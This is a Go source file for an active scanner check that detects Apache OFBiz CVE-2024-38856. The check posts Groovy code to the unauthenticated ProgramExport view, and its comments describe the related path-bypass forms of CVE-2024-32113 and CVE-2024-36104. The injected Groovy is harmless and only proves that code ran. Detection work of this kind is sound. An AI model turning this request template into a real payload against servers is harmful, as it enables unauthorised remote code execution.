package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(OFBizProgramExport{}) }

const ruleOFBizProgramExport = "app.ofbiz.cve-2024-38856"

// OFBizProgramExport checks Apache OFBiz for CVE-2024-38856 (18.12.14 and
// earlier): a request for webtools' main page (which needs no login) with
// another view after it, /webtools/control/main/ProgramExport, renders
// that view without the login check, and ProgramExport runs the Groovy it
// is given: anyone runs code on the server. Exploited widely (CISA KEV).
//
// It posts ProgramExport, through main, Groovy that throws an exception
// whose message is a random marker and a product: both in the page mean
// the Groovy ran. It runs nothing else (and passes the denylist OFBiz
// added to its forms).
//
// CVE-2024-32113 (forgotPassword;/ProgramExport, before 18.12.13) and
// CVE-2024-36104 (forgotPassword/%2e/%2e/ProgramExport, before 18.12.14)
// reach the same view; every release they affect also has this flaw (and
// answers every one of those paths), so this finding stands for them.
// Validated on 18.12.12, 18.12.13, 18.12.14 and 18.12.15 in
// test/labs/ofbiz-programexport.
type OFBizProgramExport struct{}

func (OFBizProgramExport) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.ofbiz-programexport",
		Name: "Apache OFBiz ProgramExport without credentials (CVE-2024-38856)",
		Description: "On Apache OFBiz, posts /webtools/control/main/ProgramExport Groovy that throws an exception holding " +
			"a marker and a product: both in the page mean the view runs code without a login. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Affects:       []engine.Affected{{Product: "apache_ofbiz", Versions: []string{"<18.12.15"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "ofbiz", "java", "rce", "auth"},
		Rules:         []string{ruleOFBizProgramExport},
	}
}

func (OFBizProgramExport) Run(ctx context.Context, env *engine.Env) error {
	base := ofbizBase(ctx, env)
	if base == nil {
		return nil
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	groovy := fmt.Sprintf(`throw new Exception("%s"+(%d*%d));`, marker, a, b)
	var body bytes.Buffer
	w := multipart.NewWriter(&body)
	_ = w.WriteField("groovyProgram", groovy)
	_ = w.Close()
	endpoint := base.ResolveReference(&url.URL{Path: "webtools/control/main/ProgramExport"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, &body)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = groovy
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "ProgramExport, reached through webtools' main page without a login, ran the " +
		"Groovy: the exception it threw (the marker and the product) is in the page"}
	env.Emit(finding.Finding{RuleID: ruleOFBizProgramExport, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "groovyProgram", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
